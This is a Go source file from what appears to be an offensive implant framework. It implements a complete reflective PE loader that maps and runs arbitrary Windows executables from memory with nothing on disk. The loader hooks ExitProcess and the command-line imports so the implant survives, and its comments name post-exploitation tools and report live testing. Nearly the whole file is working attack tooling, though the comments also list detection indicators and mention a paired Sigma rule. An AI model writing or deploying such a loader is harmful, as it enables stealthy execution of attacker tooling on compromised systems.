package bof

import (
	"bytes"
	"context"
	"debug/pe"
	"encoding/binary"
	"fmt"
	"io"
	"os"
	"strings"
	"syscall"
	"time"
	"unsafe"

	"golang.org/x/sys/windows"
)

// RunPE runs a COMPLETE Windows PE image straight from memory — the engine
// behind the command package's Windows `run --reflect` path (reflect_windows.go),
// the counterpart to the Linux memfd loader. It is the fileless full-image
// loader that closes the platform-parity gap: Linux has memfd_create + exec,
// Windows has this in-process reflective PE loader.
//
//	loader_windows.go (RunObject): loads a relocatable COFF .o INTO the rascal, no
//	                               new image — but needs a purpose-built BOF object.
//	RunPE (this file):             maps and runs ANY complete native PE (EXE/DLL)
//	                               from memory, in-process, no child, nothing on
//	                               disk — for arbitrary operator tooling.
//
// It lives in pkg/bof (rather than pkg/command) alongside the COFF loader
// because both are in-memory Windows object loaders doing the same foreign-memory
// (VirtualAlloc/unsafe) work — a pattern CI's `go vet` deliberately excludes for
// this package. reflect_windows.go stays a thin, vet-clean wrapper.
//
// MECHANISM (standard reflective loading, MITRE ATT&CK T1620):
//  1. VirtualAlloc SizeOfImage (RW), copy headers + sections to their RVAs.
//  2. Apply base relocations if the alloc base != preferred ImageBase.
//  3. Resolve the import table (LoadLibraryA + GetProcAddress per descriptor).
//  4. Re-protect each section to its final page permissions (RX/RW/R).
//  5. Register the x64 exception/unwind table (RtlAddFunctionTable) so C++/SEH
//     tools that throw or unwind don't crash.
//  6. Run TLS callbacks (PROCESS_ATTACH), then call the entry point.
//
// SURVIVING THE PAYLOAD: a normal EXE's CRT calls ExitProcess at the end of
// main — which would kill the whole rascal. We run the entry on its own OS
// thread (CreateThread) and redirect the PE's imported kernel32!ExitProcess to
// ntdll!RtlExitUserThread, so the payload thread exits cleanly and the rascal
// survives. argv is delivered by hooking the PE's GetCommandLineA/W imports to
// return an operator-supplied command line, and GetModuleHandle(NULL) to return
// the mapped base (so tools that self-reference resolve their own image).
//
// OUTPUT: stdout+stderr are captured with an anonymous pipe (SetStdHandle before
// the entry runs, restored after) under caller-supplied timeout / maxOutput caps.
//
// HONESTY / rest-gaps (this is fileless delivery, NOT invisibility):
//   - The mapped region is UNBACKED executable memory (no image on disk behind
//     it): the defining IOC. VirtualAlloc→VirtualProtect RX and a start address
//     in private/unbacked memory are exactly what memory-scanning EDR flags.
//   - Import resolution via LoadLibraryA is observable; RtlAddFunctionTable over
//     non-image memory is itself anomalous.
//   - The ExitProcess→ExitThread redirect only covers the PE's OWN import; a
//     tool that exits through a dynamically-linked CRT (msvcrt!exit) can still
//     tear down the process. Prefer statically-linked native tools.
//   - .NET assemblies (Rubeus/Seatbelt/SharpHound/Certify) will NOT run here:
//     they need a hosted CLR (execute-assembly), a separate module.
//   - SetStdHandle is process-global for the brief exec window (restored after).
//   - amd64 (PE32+) only; a 32-bit image is rejected with a clear error.
//
// RUNTIME STATUS: LIVE-DETONATED. Verified end-to-end on a real Windows 11 ARM64
// host (WIN-T6JBL58QBH8) under x64 emulation — a mingw amd64 image mapped, rebased
// (DIR64), imports resolved, ran from unbacked VirtualAlloc RX (memtype=PRIVATE,
// prot=PAGE_EXECUTE_READ) in-process (payload pid == harness pid, no child), argv
// arrived via the GetCommandLineA hook, and the ExitProcess→RtlExitUserThread
// redirect let the host process survive (re-entrant across back-to-back RunPE
// calls). See docs/E2E_TESTLOG.md Test 7. Paired detection ships at
// detection/sigma/reflective_pe_loader_windows.yml.
func RunPE(ctx context.Context, image []byte, argv []string, timeout time.Duration, maxOutput int) (string, error) {
	if len(image) < 64 || image[0] != 'M' || image[1] != 'Z' {
		return "", fmt.Errorf("reflect: payload is not a PE image (bad MZ magic)")
	}
	if len(argv) == 0 || argv[0] == "" {
		return "", fmt.Errorf("reflect: empty argv")
	}

	pf, err := pe.NewFile(bytes.NewReader(image))
	if err != nil {
		return "", fmt.Errorf("reflect: parse PE: %w", err)
	}
	defer pf.Close()
	oh, ok := pf.OptionalHeader.(*pe.OptionalHeader64)
	if !ok {
		return "", fmt.Errorf("reflect: only PE32+ (amd64) images are supported; this is a 32-bit PE")
	}

	loaded, err := mapImage(image, pf, oh)
	if err != nil {
		return "", err
	}
	defer loaded.free()

	// Deliver argv + let self-referencing tools resolve their own base, and make
	// the payload's exit tear down only its thread, not the rascal.
	if err := loaded.resolveImports(argv); err != nil {
		return "", err
	}
	if err := loaded.protectSections(); err != nil {
		return "", err
	}
	loaded.registerExceptionTable()
	defer loaded.deregisterExceptionTable()
	loaded.runTLSCallbacks()

	// Capture stdout+stderr for the duration of the entry-point call.
	cap, capErr := newStdCapture(maxOutput)
	if capErr != nil {
		return "", fmt.Errorf("reflect: set up output capture: %w", capErr)
	}

	execCtx, cancel := context.WithTimeout(ctx, timeout)
	defer cancel()

	entry := loaded.base + uintptr(oh.AddressOfEntryPoint)
	runErr := loaded.callEntryOnThread(execCtx, entry, timeout)

	out := cap.finish() // restores std handles, returns captured bytes (capped)

	output := strings.TrimSpace(string(out))
	if execCtx.Err() == context.DeadlineExceeded {
		output = fmt.Sprintf("[killed: PE thread exceeded %s timeout]\n%s", timeout, output)
		return output, execCtx.Err()
	}
	if len(out) >= maxOutput {
		output += "\n[truncated: output exceeded limit]"
	}
	if runErr != nil && output == "" {
		output = runErr.Error()
	}
	return output, runErr
}

// ---- mapped image -----------------------------------------------------------

type peMappedImage struct {
	base       uintptr
	size       uintptr
	oh         *pe.OptionalHeader64
	sections   []*pe.Section
	funcTable  uintptr // base of the registered RUNTIME_FUNCTION array, or 0
	argBuf     uintptr // VirtualAlloc'd, non-GC storage for cmdline strings + hooks
	argBufSize uintptr
	hooks      peImportHooks
}

// data directory indices
const (
	peDirExport    = 0
	peDirImport    = 1
	peDirException = 3
	peDirBaseReloc = 5
	peDirTLS       = 9
)

const (
	peImageOrdinalFlag64 = uint64(1) << 63
	peRelBasedAbsolute   = 0
	peRelBasedDir64      = 10
)

func mapImage(image []byte, pf *pe.File, oh *pe.OptionalHeader64) (*peMappedImage, error) {
	size := uintptr(oh.SizeOfImage)

	// Prefer the linker's ImageBase (avoids relocations); fall back to anywhere.
	base, err := peVirtualAlloc(uintptr(oh.ImageBase), size, windows.MEM_RESERVE|windows.MEM_COMMIT, windows.PAGE_READWRITE)
	if err != nil || base == 0 {
		base, err = peVirtualAlloc(0, size, windows.MEM_RESERVE|windows.MEM_COMMIT, windows.PAGE_READWRITE)
	}
	if err != nil || base == 0 {
		return nil, fmt.Errorf("reflect: VirtualAlloc %d bytes failed: %v", size, err)
	}
	m := &peMappedImage{base: base, size: size, oh: oh, sections: pf.Sections}

	// Headers.
	hdrLen := int(oh.SizeOfHeaders)
	if hdrLen > len(image) {
		hdrLen = len(image)
	}
	copy(peMemSlice(base, hdrLen), image[:hdrLen])

	// Sections: raw file bytes → their virtual address.
	for _, s := range pf.Sections {
		if s.Size == 0 {
			continue
		}
		off := int(s.Offset)
		n := int(s.Size)
		if off < 0 || off+n > len(image) {
			m.free()
			return nil, fmt.Errorf("reflect: section %q raw range out of bounds", s.Name)
		}
		copy(peMemSlice(base+uintptr(s.VirtualAddress), n), image[off:off+n])
	}

	if err := m.applyRelocations(); err != nil {
		m.free()
		return nil, err
	}
	return m, nil
}

// applyRelocations rebases DIR64 fixups when the alloc base differs from the
// linker's preferred ImageBase.
func (m *peMappedImage) applyRelocations() error {
	delta := int64(m.base) - int64(m.oh.ImageBase)
	if delta == 0 {
		return nil
	}
	dd := m.oh.DataDirectory[peDirBaseReloc]
	if dd.Size == 0 {
		return fmt.Errorf("reflect: image needs relocation (base moved) but has no .reloc table")
	}
	p := m.base + uintptr(dd.VirtualAddress)
	end := p + uintptr(dd.Size)
	for p < end {
		blkVA := binary.LittleEndian.Uint32(peMemSlice(p, 4))
		blkSize := binary.LittleEndian.Uint32(peMemSlice(p+4, 4))
		if blkSize < 8 {
			break
		}
		count := (int(blkSize) - 8) / 2
		entries := peMemSlice(p+8, count*2)
		for i := 0; i < count; i++ {
			e := binary.LittleEndian.Uint16(entries[i*2 : i*2+2])
			typ := e >> 12
			off := uintptr(e & 0x0fff)
			switch typ {
			case peRelBasedAbsolute:
				// padding, skip
			case peRelBasedDir64:
				at := m.base + uintptr(blkVA) + off
				v := binary.LittleEndian.Uint64(peMemSlice(at, 8))
				binary.LittleEndian.PutUint64(peMemSlice(at, 8), uint64(int64(v)+delta))
			default:
				return fmt.Errorf("reflect: unsupported relocation type %d", typ)
			}
		}
		p += uintptr(blkSize)
	}
	return nil
}

// resolveImports walks the import directory, loads each DLL, and fills the IAT.
// A handful of kernel32 imports are redirected to loader-supplied shims so the
// payload gets our argv, sees its own base, and exits its thread (not the
// process). Those shims + the command-line strings live in a dedicated
// VirtualAlloc'd, non-GC buffer that stays valid for the payload's lifetime.
func (m *peMappedImage) resolveImports(argv []string) error {
	if err := m.buildHooks(argv); err != nil {
		return err
	}
	dd := m.oh.DataDirectory[peDirImport]
	if dd.Size == 0 {
		return nil // static/no imports
	}
	desc := m.base + uintptr(dd.VirtualAddress)
	const descSize = 20 // IMAGE_IMPORT_DESCRIPTOR
	for {
		origFirstThunk := binary.LittleEndian.Uint32(peMemSlice(desc, 4))
		nameRVA := binary.LittleEndian.Uint32(peMemSlice(desc+12, 4))
		firstThunk := binary.LittleEndian.Uint32(peMemSlice(desc+16, 4))
		if nameRVA == 0 && firstThunk == 0 {
			break
		}
		dllName := peCStrAt(m.base + uintptr(nameRVA))
		hmod, err := peLoadLibrary(dllName)
		if err != nil || hmod == 0 {
			return fmt.Errorf("reflect: LoadLibrary(%q): %v", dllName, err)
		}

		lookup := origFirstThunk // INT (names); fall back to IAT if absent
		if lookup == 0 {
			lookup = firstThunk
		}
		lp := m.base + uintptr(lookup)
		iat := m.base + uintptr(firstThunk)
		for {
			orig := binary.LittleEndian.Uint64(peMemSlice(lp, 8))
			if orig == 0 {
				break
			}
			var proc uintptr
			var fname string
			if orig&peImageOrdinalFlag64 != 0 {
				ordinal := uint16(orig & 0xffff)
				proc, err = peGetProcByOrdinal(hmod, ordinal)
			} else {
				// IMAGE_IMPORT_BY_NAME: WORD hint + name string
				fname = peCStrAt(m.base + uintptr(uint32(orig)) + 2)
				if hooked := m.hookFor(dllName, fname); hooked != 0 {
					proc = hooked
				} else {
					proc, err = peGetProcByName(hmod, fname)
				}
			}
			if err != nil || proc == 0 {
				return fmt.Errorf("reflect: resolve %s!%s: %v", dllName, fname, err)
			}
			binary.LittleEndian.PutUint64(peMemSlice(iat, 8), uint64(proc))
			lp += 8
			iat += 8
		}
		desc += descSize
	}
	return nil
}

// protectSections sets each mapped section to its final page protection.
func (m *peMappedImage) protectSections() error {
	const (
		scnExec  = 0x20000000
		scnRead  = 0x40000000
		scnWrite = 0x80000000
	)
	for _, s := range m.sections {
		vsz := uintptr(s.VirtualSize)
		if vsz == 0 {
			vsz = uintptr(s.Size)
		}
		if vsz == 0 {
			continue
		}
		c := s.Characteristics
		var prot uint32
		switch {
		case c&scnExec != 0 && c&scnWrite != 0:
			prot = windows.PAGE_EXECUTE_READWRITE
		case c&scnExec != 0 && c&scnRead != 0:
			prot = windows.PAGE_EXECUTE_READ
		case c&scnExec != 0:
			prot = windows.PAGE_EXECUTE
		case c&scnWrite != 0:
			prot = windows.PAGE_READWRITE
		default:
			prot = windows.PAGE_READONLY
		}
		var old uint32
		if err := peVirtualProtect(m.base+uintptr(s.VirtualAddress), vsz, prot, &old); err != nil {
			return fmt.Errorf("reflect: VirtualProtect %q: %w", s.Name, err)
		}
	}
	return nil
}

func (m *peMappedImage) registerExceptionTable() {
	dd := m.oh.DataDirectory[peDirException]
	if dd.Size == 0 {
		return
	}
	m.funcTable = m.base + uintptr(dd.VirtualAddress)
	const runtimeFunctionSize = 12 // 3 x DWORD
	count := dd.Size / runtimeFunctionSize
	if count == 0 {
		m.funcTable = 0
		return
	}
	// BOOLEAN RtlAddFunctionTable(PRUNTIME_FUNCTION, DWORD entryCount, DWORD64 base)
	r, _, _ := pRtlAddFunctionTable.Call(m.funcTable, uintptr(count), m.base)
	if r == 0 {
		m.funcTable = 0 // registration failed; nothing to deregister
	}
}

func (m *peMappedImage) deregisterExceptionTable() {
	if m.funcTable != 0 {
		pRtlDeleteFunctionTable.Call(m.funcTable)
		m.funcTable = 0
	}
}

// runTLSCallbacks invokes each PIMAGE_TLS_CALLBACK with DLL_PROCESS_ATTACH.
func (m *peMappedImage) runTLSCallbacks() {
	dd := m.oh.DataDirectory[peDirTLS]
	if dd.Size == 0 {
		return
	}
	// IMAGE_TLS_DIRECTORY64: AddressOfCallBacks is at offset 24 (VA, absolute).
	tls := m.base + uintptr(dd.VirtualAddress)
	cbArray := uintptr(binary.LittleEndian.Uint64(peMemSlice(tls+24, 8)))
	if cbArray == 0 {
		return
	}
	for {
		cb := uintptr(binary.LittleEndian.Uint64(peMemSlice(cbArray, 8)))
		if cb == 0 {
			break
		}
		// VOID callback(PVOID DllHandle, DWORD Reason, PVOID Reserved)
		peSyscallN(cb, m.base, 1 /*DLL_PROCESS_ATTACH*/, 0)
		cbArray += 8
	}
}

// callEntryOnThread runs the entry point on its own OS thread so the payload's
// exit (redirected to RtlExitUserThread) tears down only that thread. Honors the
// context deadline: on timeout the thread is terminated so a hung payload can't
// pin the rascal.
func (m *peMappedImage) callEntryOnThread(ctx context.Context, entry uintptr, timeout time.Duration) error {
	// CreateThread(NULL, 0, entry, NULL, 0, NULL) — the CRT entry ignores its
	// parameter; ExitProcess is redirected to RtlExitUserThread via the IAT hook.
	hThread, _, err := pCreateThread.Call(0, 0, entry, 0, 0, 0)
	if hThread == 0 {
		return fmt.Errorf("reflect: CreateThread: %v", err)
	}
	defer windows.CloseHandle(windows.Handle(hThread))

	deadline := timeout
	if d, ok := ctx.Deadline(); ok {
		if until := time.Until(d); until < deadline {
			deadline = until
		}
	}
	ms := uint32(deadline / time.Millisecond)
	r, _, _ := pWaitForSingleObject.Call(hThread, uintptr(ms))
	const waitTimeout = 0x102
	if r == waitTimeout {
		pTerminateThread.Call(hThread, 1)
		return context.DeadlineExceeded
	}
	return nil
}

func (m *peMappedImage) free() {
	if m.base != 0 {
		pVirtualFree.Call(m.base, 0, windows.MEM_RELEASE)
		m.base = 0
	}
	if m.argBuf != 0 {
		pVirtualFree.Call(m.argBuf, 0, windows.MEM_RELEASE)
		m.argBuf = 0
	}
}

// ---- IAT hooks (argv / self-base / thread-exit) -----------------------------

type peImportHooks struct {
	getCmdLineA    uintptr
	getCmdLineW    uintptr
	getModuleHW    uintptr
	getModuleHA    uintptr
	exitThreadShim uintptr
}

// buildHooks stashes the operator command line (ANSI + wide) in non-GC memory
// and mints the callbacks the IAT will point at. The shims are stored per-image
// (not in a package global) so concurrent RunPE calls don't clobber each other.
//
// NOTE: windows.NewCallback slots are process-global and CANNOT be released, so
// each RunPE permanently consumes 4 of the ~2000-per-process budget. That is far
// beyond any realistic number of reflective runs in a single rascal lifetime, but
// it is a hard ceiling, not a leak that self-heals.
func (m *peMappedImage) buildHooks(argv []string) error {
	cmd := peBuildCommandLine(argv)
	ansi := append([]byte(cmd), 0)
	wide := windows.StringToUTF16(cmd) // NUL-terminated []uint16

	need := uintptr(len(ansi)) + uintptr(len(wide)*2) + 16
	buf, err := peVirtualAlloc(0, need, windows.MEM_COMMIT|windows.MEM_RESERVE, windows.PAGE_READWRITE)
	if err != nil || buf == 0 {
		return fmt.Errorf("reflect: alloc arg buffer: %v", err)
	}
	m.argBuf = buf
	m.argBufSize = need

	ansiPtr := buf
	copy(peMemSlice(ansiPtr, len(ansi)), ansi)
	widePtr := (ansiPtr + uintptr(len(ansi)) + 7) &^ 7 // 8-align
	copy(peMemSlice(widePtr, len(wide)*2), peAsBytes(wide))

	base := m.base
	m.hooks.getCmdLineA = windows.NewCallback(func() uintptr { return ansiPtr })
	m.hooks.getCmdLineW = windows.NewCallback(func() uintptr { return widePtr })
	m.hooks.getModuleHA = windows.NewCallback(func(name uintptr) uintptr {
		if name == 0 {
			return base
		}
		h, _, _ := pGetModuleHandleA.Call(name)
		return h
	})
	m.hooks.getModuleHW = windows.NewCallback(func(name uintptr) uintptr {
		if name == 0 {
			return base
		}
		h, _, _ := pGetModuleHandleW.Call(name)
		return h
	})
	// ExitProcess(code) → RtlExitUserThread(code): only the payload thread dies.
	m.hooks.exitThreadShim = pRtlExitUserThread.Addr()
	return nil
}

// hookFor returns a loader shim address for the small set of intercepted
// kernel32 imports, or 0 to resolve normally.
func (m *peMappedImage) hookFor(dll, fn string) uintptr {
	if !strings.EqualFold(dll, "kernel32.dll") && !strings.EqualFold(dll, "kernel32") {
		return 0
	}
	switch fn {
	case "ExitProcess":
		return m.hooks.exitThreadShim
	case "GetCommandLineA":
		return m.hooks.getCmdLineA
	case "GetCommandLineW":
		return m.hooks.getCmdLineW
	case "GetModuleHandleA":
		return m.hooks.getModuleHA
	case "GetModuleHandleW":
		return m.hooks.getModuleHW
	}
	return 0
}

// peBuildCommandLine joins argv into a single Windows command line, quoting any
// element containing whitespace or quotes (CommandLineToArgvW-compatible enough
// for typical tools).
func peBuildCommandLine(argv []string) string {
	parts := make([]string, len(argv))
	for i, a := range argv {
		if a == "" || strings.ContainsAny(a, " \t\"") {
			parts[i] = `"` + strings.ReplaceAll(a, `"`, `\"`) + `"`
		} else {
			parts[i] = a
		}
	}
	return strings.Join(parts, " ")
}

// ---- stdout/stderr capture --------------------------------------------------

type peStdCapture struct {
	rd, wr    windows.Handle
	savedOut  windows.Handle
	savedErr  windows.Handle
	buf       bytes.Buffer
	done      chan struct{}
	readFile  *os.File
	maxOutput int
}

func newStdCapture(maxOutput int) (*peStdCapture, error) {
	var rd, wr windows.Handle
	sa := &windows.SecurityAttributes{InheritHandle: 1}
	sa.Length = uint32(unsafe.Sizeof(*sa))
	if err := windows.CreatePipe(&rd, &wr, sa, 1<<20); err != nil {
		return nil, err
	}
	c := &peStdCapture{rd: rd, wr: wr, done: make(chan struct{}), maxOutput: maxOutput}
	c.savedOut, _ = windows.GetStdHandle(windows.STD_OUTPUT_HANDLE)
	c.savedErr, _ = windows.GetStdHandle(windows.STD_ERROR_HANDLE)
	windows.SetStdHandle(windows.STD_OUTPUT_HANDLE, wr)
	windows.SetStdHandle(windows.STD_ERROR_HANDLE, wr)

	c.readFile = os.NewFile(uintptr(rd), "pe-stdout")
	go func() {
		io.CopyN(&c.buf, c.readFile, int64(maxOutput)) // capped drain
		io.Copy(io.Discard, c.readFile)                // swallow any overflow so writers don't block
		close(c.done)
	}()
	return c, nil
}

// finish restores the std handles, closes the write end, waits for the drain,
// and returns the captured bytes.
func (c *peStdCapture) finish() []byte {
	windows.SetStdHandle(windows.STD_OUTPUT_HANDLE, c.savedOut)
	windows.SetStdHandle(windows.STD_ERROR_HANDLE, c.savedErr)
	windows.CloseHandle(c.wr) // EOF for the reader
	<-c.done
	c.readFile.Close() // closes rd
	b := c.buf.Bytes()
	if len(b) > c.maxOutput {
		b = b[:c.maxOutput]
	}
	return b
}

// ---- low-level windows helpers ----------------------------------------------
//
// These reuse the kernel32/ntdll lazy-DLL procs; procs not already declared in
// loader_windows.go are declared here.

var (
	ntdll = syscall.NewLazyDLL("ntdll.dll")

	pGetModuleHandleW       = kernel32.NewProc("GetModuleHandleW")
	pCreateThread           = kernel32.NewProc("CreateThread")
	pWaitForSingleObject    = kernel32.NewProc("WaitForSingleObject")
	pTerminateThread        = kernel32.NewProc("TerminateThread")
	pRtlAddFunctionTable    = kernel32.NewProc("RtlAddFunctionTable")
	pRtlDeleteFunctionTable = kernel32.NewProc("RtlDeleteFunctionTable")
	pRtlExitUserThread      = ntdll.NewProc("RtlExitUserThread")
)

func peVirtualAlloc(addr, size uintptr, allocType, protect uint32) (uintptr, error) {
	r, _, err := pVirtualAlloc.Call(addr, size, uintptr(allocType), uintptr(protect))
	if r == 0 {
		return 0, err
	}
	return r, nil
}

func peVirtualProtect(addr, size uintptr, protect uint32, old *uint32) error {
	r, _, err := pVirtualProtect.Call(addr, size, uintptr(protect), uintptr(unsafe.Pointer(old)))
	if r == 0 {
		return err
	}
	return nil
}

func peLoadLibrary(name string) (uintptr, error) {
	cn := append([]byte(name), 0)
	r, _, err := pLoadLibraryA.Call(uintptr(unsafe.Pointer(&cn[0])))
	if r == 0 {
		return 0, err
	}
	return r, nil
}

func peGetProcByName(hmod uintptr, name string) (uintptr, error) {
	cn := append([]byte(name), 0)
	r, _, err := pGetProcAddress.Call(hmod, uintptr(unsafe.Pointer(&cn[0])))
	if r == 0 {
		return 0, err
	}
	return r, nil
}

func peGetProcByOrdinal(hmod uintptr, ordinal uint16) (uintptr, error) {
	r, _, err := pGetProcAddress.Call(hmod, uintptr(ordinal))
	if r == 0 {
		return 0, err
	}
	return r, nil
}

func peSyscallN(fn uintptr, args ...uintptr) uintptr {
	r, _, _ := syscall.SyscallN(fn, args...)
	return r
}

// peMemSlice returns a byte slice that ALIASES process memory at addr — writes go
// straight to the mapped image. Bounded by n; the caller guarantees the range
// is inside an allocation it owns.
func peMemSlice(addr uintptr, n int) []byte {
	if n <= 0 {
		return nil
	}
	return unsafe.Slice((*byte)(unsafe.Pointer(addr)), n)
}

// peCStrAt reads a NUL-terminated ASCII string from process memory.
func peCStrAt(addr uintptr) string {
	var b []byte
	for i := 0; ; i++ {
		ch := *(*byte)(unsafe.Pointer(addr + uintptr(i)))
		if ch == 0 {
			break
		}
		b = append(b, ch)
	}
	return string(b)
}

func peAsBytes(u []uint16) []byte {
	if len(u) == 0 {
		return nil
	}
	return unsafe.Slice((*byte)(unsafe.Pointer(&u[0])), len(u)*2)
}
